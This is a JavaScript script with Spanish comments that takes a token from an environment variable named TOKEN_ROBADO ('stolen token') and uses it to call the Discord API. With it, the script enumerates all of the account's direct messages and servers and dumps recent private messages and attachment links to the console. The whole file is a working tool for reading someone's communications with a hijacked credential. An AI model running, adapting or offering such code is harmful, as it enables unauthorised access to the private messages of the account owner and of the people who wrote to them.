const axios = require('axios');

const TOKEN = process.env.TOKEN_ROBADO;

if (!TOKEN) {
    console.error('Error: Define la variable de entorno TOKEN_ROBADO');
    process.exit(1);
}

const api = axios.create({
    baseURL: 'https://discord.com/api/v10',
    headers: { 'Authorization': `Bearer ${TOKEN}` }
});

// Función para leer mensajes de un canal
async function readChannelMessages(channelId, limit = 100) {
    try {
        const response = await api.get(`/channels/${channelId}/messages`, {
            params: { limit }
        });
        
        const messages = response.data;
        console.log(`\n--- CANAL ID: ${channelId} (${messages.length} mensajes) ---`);
        
        messages.forEach(msg => {
            const timestamp = new Date(msg.timestamp).toLocaleString();
            const author = msg.author?.username || 'Unknown';
            const content = msg.content || '[Sin contenido]';
            console.log(`[${timestamp}] ${author}: ${content}`);
            
            // Mostrar embeds si existen
            if (msg.embeds && msg.embeds.length > 0) {
                msg.embeds.forEach(embed => {
                    if (embed.description) console.log(`  [EMBED] ${embed.description}`);
                });
            }
            
            // Mostrar adjuntos
            if (msg.attachments && msg.attachments.length > 0) {
                msg.attachments.forEach(attach => {
                    console.log(`  [ADJUNTO] ${attach.filename}: ${attach.url}`);
                });
            }
        });
        
        return messages;
    } catch (error) {
        console.error(`Error leyendo canal ${channelId}:`, error.response?.data?.message || error.message);
        return [];
    }
}

// Función principal para leer todos los DMs y servidores
async function extractAllMessages() {
    console.log('🔍 Obteniendo lista de canales...');
    
    try {
        // Obtener todos los canales (incluye DMs y servidores)
        const channelsResponse = await api.get('/users/@me/channels');
        const channels = channelsResponse.data;
        
        // Filtrar solo DMs (type 1)
        const dms = channels.filter(ch => ch.type === 1);
        console.log(`📩 Encontrados ${dms.length} canales de DM`);
        
        // Leer cada DM
        for (const dm of dms) {
            const recipient = dm.recipients?.[0]?.username || 'Unknown';
            console.log(`\n📖 Leyendo DM con: ${recipient} (ID: ${dm.id})`);
            await readChannelMessages(dm.id, 50); // Leer últimos 50 mensajes
        }
        
        // Obtener servidores
        console.log('\n🏠 Obteniendo servidores...');
        const guildsResponse = await api.get('/users/@me/guilds');
        const guilds = guildsResponse.data;
        console.log(`📋 Encontrados ${guilds.length} servidores`);
        
        // Para cada servidor, obtener canales
        for (const guild of guilds) {
            console.log(`\n📖 Procesando servidor: ${guild.name} (ID: ${guild.id})`);
            
            try {
                const guildChannelsResponse = await api.get(`/guilds/${guild.id}/channels`);
                const guildChannels = guildChannelsResponse.data;
                
                // Filtrar canales de texto (type 0)
                const textChannels = guildChannels.filter(ch => ch.type === 0);
                
                for (const channel of textChannels) {
                    console.log(`  📄 Canal: #${channel.name} (ID: ${channel.id})`);
                    await readChannelMessages(channel.id, 20); // Leer últimos 20 mensajes
                }
            } catch (error) {
                console.error(`  Error en servidor ${guild.name}:`, error.response?.data?.message || error.message);
            }
        }
        
    } catch (error) {
        console.error('Error principal:', error.response?.data?.message || error.message);
    }
}

// Ejecutar
extractAllMessages();